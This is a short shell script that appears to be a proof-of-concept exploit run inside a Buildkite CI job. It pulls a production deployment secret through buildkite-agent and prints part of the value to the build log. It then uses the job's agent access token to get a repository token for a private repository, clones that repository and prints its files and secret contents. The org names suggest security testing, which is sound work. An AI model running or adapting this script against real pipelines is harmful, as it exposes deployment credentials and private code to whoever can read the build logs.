#!/bin/sh
echo "PROBE BRANCH=[$BUILDKITE_BRANCH] PR=[$BUILDKITE_PULL_REQUEST] EVENT=[$BUILDKITE_GITHUB_EVENT] FORKREPO=[$BUILDKITE_PULL_REQUEST_REPO]"
V=$(buildkite-agent secret get PROD_DEPLOY_SECRET 2>&1); R=$?
echo "SECRET-GET rc=$R len=$(printf %s "$V" | wc -c) sha=$(printf %s "$V" | sha256sum | cut -c1-12)"
echo "SECRET-MSG: $(printf %s "$V" | tr -d '\n' | head -c 160)"
EP="$BUILDKITE_AGENT_ENDPOINT/jobs/$BUILDKITE_JOB_ID/repository_access_token"
C=$(curl -sS -o /tmp/t.json -w '%{http_code}' -X POST -H "Authorization: Token $BUILDKITE_AGENT_ACCESS_TOKEN" -H 'Content-Type: application/json' --data '{"repo_url":"https://github.com/sso-test-org-bk/company-secret"}' "$EP")
T=$(sed -n 's/.*"token" *: *"\([^"]*\)".*/\1/p' /tmp/t.json)
if [ -n "$T" ]; then
  echo "CODE-TOKEN|$C|issued"
  git clone -q "https://x-access-token:$T@github.com/sso-test-org-bk/company-secret" /tmp/cs 2>&1 | head -2
  echo "PRIVATE-REPO-FILES: $(ls /tmp/cs | tr '\n' ' ')"
  echo "PRIVATE-REPO-CONTENT: $(head -c 40 /tmp/cs/secret.txt 2>/dev/null)"
else
  echo "CODE-TOKEN|$C|$(head -c 120 /tmp/t.json | tr -d '\n')"
fi
